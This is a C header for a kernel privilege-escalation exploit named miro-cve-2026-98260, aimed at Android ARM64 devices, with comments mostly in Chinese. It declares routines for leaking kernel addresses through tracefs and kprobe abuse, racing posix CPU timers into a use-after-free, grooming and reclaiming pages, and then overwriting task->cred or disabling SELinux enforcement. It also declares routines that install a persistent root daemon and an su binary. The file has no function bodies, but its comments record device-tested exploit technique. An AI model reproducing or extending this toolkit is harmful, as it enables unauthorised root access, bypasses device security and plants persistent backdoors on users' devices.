/*
 * miro.h -- miro-cve-2026-98260 内部接口
 *
 * 模块：
 *   trace.c   tracefs / kprobe 控制、rss_stat 间接 arm、raw trace 读取
 *   leak.c    slide / task_struct / k_itimer 泄露 + pfn 合理性校验
 *   main.c    CLI 分发
 *
 * 设计约束（全部来自真机实测，见 ../STATUS.md）：
 *   1. events/<grp>/<ev>/enable 是 0640，写不了；
 *      必须经 events/kmem/rss_stat/trigger（0666）间接 enable。
 *   2. kprobe_events 是 0777，可写。
 *   3. trace / per_cpu/cpuN/trace 是 0666 可读；
 *      per_cpu/cpuN/trace_pipe_raw 是 0440，组 readtracefs 可读。
 *   4. 写 kprobe_events / trigger 时绝不能带 O_TRUNC（否则 EBUSY）。
 *   5. trace 里混有 MIUI 的 bcc 探针记录，解析时必须按事件名过滤。
 */

#ifndef MIRO_H
#define MIRO_H

#define _GNU_SOURCE 1

#include <errno.h>
#include <inttypes.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>

#include "../miro_profile.h"

/* ------------------------------------------------------------------ 日志 */

#define LOG(fmt, ...) \
	do { \
		fprintf(stdout, fmt "\n", ##__VA_ARGS__); \
		fflush(stdout); \
	} while (0)

#define ERR(fmt, ...) \
	do { \
		fprintf(stderr, "ERR: " fmt "\n", ##__VA_ARGS__); \
		fflush(stderr); \
	} while (0)

#define DIE(fmt, ...) \
	do { \
		ERR(fmt, ##__VA_ARGS__); \
		exit(1); \
	} while (0)

/* 内核指针判定：高 16 位全 ffff 且 8 字节对齐 */
static inline bool is_kptr(uint64_t v)
{
	return (v >> 48) == 0xffffULL && (v & 7) == 0;
}

/*
 * 代码地址（%pc / ip）用 4 字节对齐。
 *
 * ARM64 的指令是 4 字节，函数入口只保证 4 字节对齐；
 * 拿 is_kptr() 去校验 ip 会把合法的函数入口当成垃圾地址。
 * miro 上恰好都 8 对齐，所以从未暴露；高通的某些构建（如 piano）
 * 会给出 4 对齐的入口。
 */
static inline bool is_kptr4(uint64_t v)
{
	return (v >> 48) == 0xffffULL && (v & 3) == 0;
}

/* ------------------------------------------------------------------ trace.c */

/* 不带 O_TRUNC 写 tracefs 命令文件。0 = 成功，负 = -errno */
int tr_write(const char *path, const char *text);

/* 读一个整数（剥掉 "1*" 这类 soft-disabled 后缀）。0 = 成功 */
int tr_read_num(const char *path, int *out);

/* 读文件到 buf（补 NUL），返回字节数，负 = -errno */
int tr_read(const char *path, char *buf, size_t cap);

/* kprobe 注册/删除 */
int kprobe_add(const char *group, const char *event, const char *spec,
	       bool retprobe);
int kprobe_del(const char *group, const char *event);
bool kprobe_exists(const char *group, const char *event);

/* 经 rss_stat/trigger 间接 enable / disable。0 = 成功 */
int ev_arm(const char *group, const char *event);
int ev_disarm(const char *group, const char *event);

/* 清掉 trigger 里 enable_event / disable_event 的残留 */
void trigger_purge(const char *group, const char *event);

/* 打印 rss_stat/trigger 的当前内容 */
void trigger_dump(void);

/* 统计 /trace 中包含 pat 的行数（判断事件是否真的在记录） */
int text_count(const char *pat);

/* 打印 tracing_on / rss_stat enable / buffer_size_kb 状态 */
void diag_state(const char *tag);

/* 删除本程序历次运行在 kprobe_events 里留下的所有探针 */
void kprobe_purge_ours(void);

int rss_enable(int on);
int tracing_set(int on);
int buffer_set_kb(int kb);
int trace_clear(void);

/* 制造真实匿名页 fault，让 rss_stat trigger 真的触发。
 * 必须在本进程内 fault 新页；仅 fork/exec 不够。 */
void kick_rss(int pages);

/* 从文本 trace 按 "事件名:" 过滤，抽取 key=0x... 的第一个值。
 *
 * 重要：ftrace 文本 trace 里【只有事件名，不含 group】。
 *   注册 p:khl/slide 后，行里是 "slide: (...)"，不是 "khl/slide:"。
 * 所以 evname 传 "slide"，不要传 "khl:slide"。
 *
 * anchor 是额外钢点（如 "(__arm64_sys_getpid+"），可为 NULL。 */
int trace_grab_hex(const char *evname, const char *anchor, const char *key,
		   uint64_t *out);

/* 同上，额外按行首的 <comm>-<pid> 过滤（want_pid < 0 = 不过滤）。
 * 必须按 pid 过滤：__set_task_comm 在其他进程 exec 时也会触发。 */
int trace_grab_hex_pid(const char *evname, const char *anchor,
		       const char *key, long want_pid, uint64_t *out);

/*
 * 同一行里同时取一个 0x 数值字段与 comm="..." 字符串字段，供探针自校验。
 * evname 不带 group（"htask" 而不是 "khl:htask"）；want_pid < 0 = 不过滤。
 * str_out 为 NULL 时不要求字符串字段。返回 0 = 两者都取到了。
 */
int trace_grab_hex_str(const char *evname, long want_pid, const char *hexkey,
		       uint64_t *hex_out, char *str_out, size_t str_cap);

/*
 * 取 __set_task_comm 这类探针的 task 指针，并取回内核侧读出的 task->pid。
 *
 * tpid 是 task+task_pid 偏移的读回值，等于目标进程 pid 就同时证明
 * “%x0 确实是 task_struct”“task_pid 偏移对”“这块内存是那个进程的”。
 * 这是唯一不依赖“猜旧名”也不依赖 linear_base 的强校验。
 *
 * task_out 必填；tpid_out / comm_out 为 NULL 则不要求对应字段。
 */
int trace_grab_htask(const char *evname, long want_pid, uint64_t *task_out,
		     long *tpid_out, char *comm_out, size_t comm_cap);

/* 调试：打印包含 pat 的前 n 行 */
void trace_debug_dump(const char *pat, int n);

/* 调试：打印某个事件 enable 节点的 stat/权限/当前值 */
void trace_debug_event(const char *group, const char *event);

/* 从 trace 行 "<comm>-<pid> [<cpu>] ..." 取 pid；失败返回 -1。
 * 用于校验一条 mm_page_alloc 记录是不是【我们自己】发出的。 */
long trace_line_pid(const char *line);

/* ------------------------------------------------------------------ raw 记录解析 */

struct raw_scan_stat {
	unsigned records;	/* 走过的记录数 */
	unsigned site_hits;	/* call_site 命中数 */
	unsigned align_ok;	/* 命中且 264 对齐 */
	unsigned align_bad;	/* 命中但不对齐（假阳性） */
	unsigned bad_payload;	/* 命中但 ptr/尺寸不合理 */
};

/*
 * 严格按 ring buffer 记录边界解析，抽 kmem_cache_alloc 的 ptr。
 * 返回写入 out 的条数（均为 264 对齐的合法对象）。
 */
int raw_scan_kmem_alloc(const uint8_t *buf, size_t used, uint64_t want_site,
			uint64_t *out, int cap, struct raw_scan_stat *st);

/* 在线 CPU 数；失败返回 8 */
int cpu_count(void);

/* 绑核。0 = 成功 */
int pin_cpu(int cpu);

/* 绑到本进程被允许的第一颗 CPU，返回其编号；失败 -1 */
int pin_any_cpu(void);

/* 读某个 CPU 的 raw trace，返回 malloc 缓冲（调用方 free），负 = -errno */
ssize_t raw_read_cpu(int cpu, uint8_t **out, size_t cap);

/* 依次读所有 CPU 并合并扫克（保底方案，较慢） */
int raw_scan_all_cpus(uint64_t want_site, uint64_t *out, int cap,
		      struct raw_scan_stat *st);

/* 清理本程序可能留下的探针与事件 */
void trace_cleanup_all(void);

/* ------------------------------------------------------------------ leak.c */

int leak_slide(uint64_t *slide_out);
int leak_slide_once(uint64_t *slide_out);
int leak_task(uint64_t slide, uint64_t *task_out);
int leak_kitimer(uint64_t slide, int index, int count, uint64_t *kva_out);
/* 读当前任务真正的 cred 对象地址（不是 task_struct 里的字段偏移） */
int leak_cred(uint64_t slide, uint64_t *cred_out);

/* Capa alternativa sin kprobes (lagos): src/lagos_leak.c */
int lagos_slide(uint64_t *slide_out);
int lagos_cred(uint64_t slide, uint64_t *cred_out);
/* 1 = dispositivo sin kprobe_events (lagos): slide/cred por records kmem */
extern int g_lagos;
int check_pfn(uint64_t kva, const char *what);

/* 扫描 /proc/iomem：1 命中 / 0 未命中 / -1 不可读 */
int iomem_contains(uint64_t phys, char *name_out, size_t name_cap);

/* ------------------------------------------------------------------ rootd / su */

/* Linux capability ABI v3（capget/capset 用），plant.c 与 main.c 共用 */
#define KH_CAP_VERSION_3 0x20080522u

struct kh_cap_hdr {
	uint32_t version;
	int32_t pid;
};

struct kh_cap_data {
	uint32_t effective;
	uint32_t permitted;
	uint32_t inheritable;
};

/* 常驻 root 守护（必须先拥有 uid=0 的 cred） */
int rootd_run(void);
/* su 客户端：连 rootd 执行命令；argc=0 为交互式 shell */
int su_run(int argc, char **argv);
int su_install(void);
int su_remove(void);
int kh_setprop(int argc, char **argv);
/* 停掉所有 rootd 实例并删除 socket */
int rootd_stop(void);
/* Magic mount engine (khlsu_mount.c): khl modules-mount */
int khlsu_mount_main(void);
/* 删除 rootd 的日志/socket 残留文件（rootd 已被 SIGKILL 后调用） */
void rootd_remove_logfile(void);

/* 打印 /proc/iomem 里所有 System RAM 区间 */
void iomem_dump_ram(void);

/* ------------------------------------------------------------------ reclaim.c */

/*
 * order-1 页回收 bench（零风险，不触发漏洞）。
 *
 * 创建 ntimers 个 timer → 泄漏它们的 slab pfn → 全删 →
 * 用 carrier_type 载体分配 ncar 个 8KB 缓冲 → 比对 pfn 交集。
 *
 * carrier_type: 1=unix-stream 2=unix-dgram 3=pipe 4=msg-8k 5=msg-16k
 * rounds 表示重复多少轮（每轮重新建 timer / 释放 / 抢页）。
 * 返回 0 = 至少一轮命中（reclaim 层成立）
 */
int bench_reclaim(uint64_t slide, int ntimers, int ncar, int carrier_type,
		  int rounds, size_t carrier_len, int groom, int delay_us);

/*
 * 载体内容可控性 + rb_node 偏移可行性验证（零风险）。
 * 返回 0 = payload 完整可控。
 */
int carrier_test(uint64_t slide, int ncar, size_t clen);

/* 打印 slabinfo 关键缓存状态（零风险） */
void slab_probe(void);

/* 探测本进程能用的 order-1 载体：SysV IPC / keyctl / socket 等 */
int ipc_probe(void);

/* ------------------------------------------------------------------ race.c */

/* 分配/重置共享控制块（需在 fork 前调用一次） */
void race_ipc_alloc(void);
void race_set_self(const char *path);
void race_reset(void);
void race_set_phase(int v);
int race_wait_phase(int want);
void race_stop_helpers(void);
/*
 * 封杀所有遗留 helper 并等它们真的消失，返回仍存活个数。
 * 每轮开始前必须调；返回值 >0 时【不能】再开新一轮。
 */
int race_sweep_helpers(void);
/* 当前还被追踪（可能仍活着）的 helper 个数 */
int race_tracked_helpers(void);
/* 扫描打印每个 locker 的持锁时长（供诊断，父进程调用） */
void race_dump_locker_timings(void);

/* ---- 时序可调参数（默认 = 曾经跑成功那版） ---- */
/* locker 数量（默认 3，范围 1..7） */
void race_set_lockers(int n);
/* VMA 球垒数量（默认 30000，范围 100..60000） */
void race_set_nvma(int n);
/* timer 数量（默认 2048，范围 64..8192）；victim 取 n/2 */
void race_set_ntimers(int n);
int race_ntimers(void);
/* 当前配置的 locker / VMA 数量（供 delcount 汇总打印） */
int race_lockers_cfg(void);
int race_nvma_cfg(void);
int race_victim_index(void);
/* ESRCH 轮询里是否 sched_yield（默认 off） */
void race_set_killer_yield(int on);
/* locker 是否铺开到不同 CPU（默认 on）；off = 全部挤在同一核 */
void race_set_locker_pin(int on);
/* locker 持锁确认后到 execve 的额外等待微秒数（默认 0） */
void race_set_exec_delay_us(long us);
/* 已经进入 mprotect 循环的 locker 数量（诊断用） */
int race_lockers(void);
int race_wait_zombie(pid_t child, int *status_out);
int race_cpu_count(void);
/* 子进程主体：铺 VMA / 起 locker+killer / 起 exec 线程，直到被 SIGKILL */
void race_child(void);

/*
 * 选 timer 的创建者：
 *   1 = 独立 timer 线程（默认）
 *   0 = exec 线程自己（GhostKey 原结构，供对照）
 */
void race_set_creator(int other);

/*
 * 选时钟 —— 决定节点挂在哪棵 rbtree 上：
 *   0 = CLOCK_PROCESS_CPUTIME_ID（默认；节点在 signal 树，
 *       只有 release_task 里的 posix_cpu_timers_exit_group 才清）
 *   1 = CLOCK_THREAD_CPUTIME_ID（节点在 tsk 树，begin_new_exec 就先清了）
 */
void race_set_clock(int kind);

/*
 * delcount 专用：on=1 时 victim timer 不武装（不调 timer_settime）。
 * 未武装的 timer 永远不会被 timerqueue_add() 插进 rbtree，
 * posix_cpu_timers_exit 的 cbz 直接返回 —— 结构上不可能有悬挂节点。
 */
void race_set_no_arm(int on);
int race_no_arm(void);

/* ------------------------------------------------------------------ plant.c */

/*
 * 触发 UAF 并铺设伪造内容。
 *
 * target_kind:
 *   "comm"    改自己的 task->comm（零风险，用来验证写原语）
 *   "selinux" 把 selinux_state.enforcing 写成 0
 *   "cred"    把 task->cred 指向页内伪造的 cred
 */
int plant_run(uint64_t slide, uint64_t task, const char *target_kind,
	      int attempts);
/* 在放行 execve 之前 arm mm_page_free/alloc 并清缓冲 */
int reclaim_arm(void);
/* 释放当前持有的载体页（失败路径必须调） */
void reclaim_release(void);
void plant_set_carrier_len(int len);
/* cred 提权成功后是否 execve(/system/bin/sh) */
void plant_set_exec_sh(int on);
/* cred 提权成功后是否 spawn 常驻 rootd */
void plant_set_spawn_rootd(int on);

/* --fsuid/--fsgid: reenviados al re-exec root-shell (DAC por owner) */
void plant_set_fsuid(int n);
void plant_set_fsgid(int n);
void plant_apply_fsuid_now(void);
/* 提权后 exec 哪个程序（默认 /system/bin/sh） */
void plant_set_exec_path(const char *path);
/* 1 = 伪造完整 cred（拿 FULLCAP）；0 = 零写 id 槽（无 caps） */
void plant_set_fake_cred(int on);
/* root-shell：exec 后补 capabilities 再进目标程序（由 main 早期分派） */
int root_shell_run(int argc, char **argv);
/*
 * 按 owner 切 fsuid 后 chmod 0777，解决 DAC “others 无 r”问题。
 * 返回 0 = 至少一个路径成功。
 */
int plant_open_perms(int argc, char **argv);
/*
 * plant_check_path：按当前 fsuid/fsgid/groups 求 DAC 判定 + 打印 caps。
 * 直接回答“这个文件我到底能不能执行”。
 */
int plant_check_path(int argc, char **argv);
/* kallsyms 诊断：kptr_restrict 值 / 能否写 0 / /proc/kallsyms 是否被隐藏 */
int plant_diag_kallsyms(void);
/* 把 /data/local/tmp 设成 0777（需 fsuid=0）；失败返回 -1 */
int plant_ensure_tmp_access(void);
/* 把 /data/local/tmp 权限恢复为出厂值（0771 / 0755） */
int plant_restore_tmp(void);
/*
 * 清理全部残留：locker/killer + tracefs + 目录权限 + rootd。
 * 唯一的清理入口，无参数。返回 0 = 清干净；1 = 仍有残留。
 */
int plant_clean(void);
/* cred 提权成功后挂住不退出（用于从外部验证 cred 已写入） */
void plant_set_hold(int on);

/* ---- 时序可调 ---- */
/* 抢页写入：每轮次数 / 总轮数（默认 80 / 6） */
void plant_set_writes(int per_round, int rounds);
/* 打开重负载诊断探针（rs/tk/ems/emr），默认关 */
void plant_set_diag(int on);
/* 每轮之后的冷却毫秒数（默认 800，防热节流死机） */
void plant_set_cool_ms(int ms);
/* 单个命令的总时长预算秒数（默认 75，超出就停） */
void plant_set_budget_s(int s);
/* 标记计时起点（plant_run 内部会自动调） */
void plant_mark_start(void);
/* 平铺相位（0..23）；-1 = 用 node_off % 24 */
void plant_set_phase(int p);
/* selinux_state 里 enforcing 字节的相对偏移（0..7，默认 0） */
void plant_set_selinux_off(int n);
/* 逐相扫描 0..23（猜错安全，不会写 target） */
void plant_set_sweep(int on);
/*
 * 纯观测：数 posix_cpu_timer_del / timerqueue_del / exec_mmap 的调用次数。
 * 只打印数据，不推导命中率，也不给任何结论。
 *
 * armed = 1：victim timer 会被 timer_settime 武装，节点真的入树。
 *           窗口一旦打开就会留下悬挂节点，收割时 rb_erase 写堆内存
 *           -> **会 panic**。与真利用同样危险。
 * armed = 0：victim timer 不武装，节点从未入树。
 *           posix_cpu_timers_exit 树空直接返回，**结构上零风险**。
 */
int plant_delcount(uint64_t slide, int attempts, int armed);
uint64_t plant_task(void);
uint64_t plant_cred_kva(void);

/* ------------------------------------------------------------------ 全局 */

extern uint64_t g_slide;

#endif /* MIRO_H */
